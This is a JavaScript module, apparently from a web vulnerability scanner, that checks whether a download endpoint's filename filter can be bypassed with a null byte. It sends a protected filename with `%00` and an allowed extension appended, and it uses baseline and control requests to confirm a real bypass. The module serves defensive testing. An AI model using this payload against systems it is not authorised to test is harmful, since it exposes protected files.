'use strict';

/**
 * Null-byte path truncation.
 *
 * A validator checks the suffix of the whole filename; the backend truncates at
 * the first NUL and opens the prefix. `secret.pdf%00.png` therefore ends in
 * `.png` for the filter and is `secret.pdf` for the filesystem.
 *
 * The proof needs three requests:
 *   1. the protected value alone is refused;
 *   2. an allowed value is accepted (the endpoint and its success marker work);
 *   3. the protected value plus NUL plus the allowed suffix returns the
 *      protected marker.
 *
 * If (3) succeeds but (1) did not, the only difference is the NUL and suffix.
 */
const util = require('../util');

function urlFor(path, param, value) {
  return `${path}${path.includes('?') ? '&' : '?'}${encodeURIComponent(param)}=${value}`;
}

module.exports = {
  id: 'null-byte-truncation',
  name: 'Null-byte path truncation',
  category: 'Injection',
  severity: 'High',
  description:
    'Tests whether a filename filter checks the suffix of the full string while the backend stops at a NUL byte. It first proves the protected file is refused and an allowed file is served, then requests the protected name with a NUL and an allowed extension appended. It reports only when that request returns the protected content marker, so a generic 200 or an echo of the filename is not enough.',
  tags: ['null-byte', 'path-truncation', 'parser-differential', 'file-access'],
  params: [
    { name: 'path', label: 'Endpoint path', default: '/download', placeholder: '/download' },
    { name: 'param', label: 'Filename parameter', default: 'file' },
    { name: 'protectedValue', label: 'Protected filename', default: 'secret.pdf' },
    { name: 'allowedValue', label: 'Allowed filename', default: 'public.png' },
    { name: 'successMarker', label: 'Protected content marker', default: 'TOP SECRET' },
    { name: 'controlMarker', label: 'Allowed content marker', default: 'PUBLIC IMAGE' },
  ],
  async run(ctx) {
    const path = String(ctx.params.path || '/download');
    const param = String(ctx.params.param || 'file');
    const protectedValue = String(ctx.params.protectedValue || 'secret.pdf');
    const allowedValue = String(ctx.params.allowedValue || 'public.png');
    const successMarker = String(ctx.params.successMarker || 'TOP SECRET');
    const controlMarker = String(ctx.params.controlMarker || 'PUBLIC IMAGE');
    const ext = (allowedValue.match(/\.[A-Za-z0-9]+$/) || ['.png'])[0];

    /* (1) The protected file must be refused without the NUL. */
    const baseline = await ctx.http(urlFor(path, param, encodeURIComponent(protectedValue)));
    if (!baseline.ok) {
      ctx.log(`baseline request failed: ${baseline.error}`);
      return;
    }
    if (String(baseline.body || '').includes(successMarker)) {
      ctx.log('the protected file is already served directly; this is not a truncation bypass');
      return;
    }

    /* (2) The allowed file must be served; the marker proves the endpoint is
       real and the comparison is not between two error pages. */
    const control = await ctx.http(urlFor(path, param, encodeURIComponent(allowedValue)));
    if (!control.ok || !String(control.body || '').includes(controlMarker)) {
      ctx.log('the allowed file is not served; cannot distinguish a bypass from a broken endpoint');
      return;
    }

    /* (3) Protected name + NUL + allowed suffix. */
    const attackValue = `${encodeURIComponent(protectedValue)}%00${encodeURIComponent(ext)}`;
    const res = await ctx.http(urlFor(path, param, attackValue));
    if (!res.ok) {
      ctx.log(`null-byte request failed: ${res.error}`);
      return;
    }
    const body = String(res.body || '');
    if (!body.includes(successMarker)) {
      ctx.log('the null-byte request did not return the protected content');
      return;
    }

    ctx.finding({
      severity: 'High',
      title: `Null-byte truncation serves "${protectedValue}" after the filter checked "${ext}"`,
      endpoint: res.url,
      param,
      payload: `${protectedValue}\\x00${ext}`,
      confidence: 'confirmed',
      evidence: {
        status: res.status,
        baseline: baseline.status >= 400
          ? `"${protectedValue}" was refused with status ${baseline.status}`
          : `"${protectedValue}" did not return the protected marker`,
        control: `"${allowedValue}" returned "${controlMarker}"`,
        attack: `"${protectedValue}\\x00${ext}" returned "${successMarker}"`,
        parsed: 'the filter saw the allowed suffix; the backend opened the prefix before the NUL',
        sample: util.snippet(body, successMarker, 160),
      },
    });
  },
};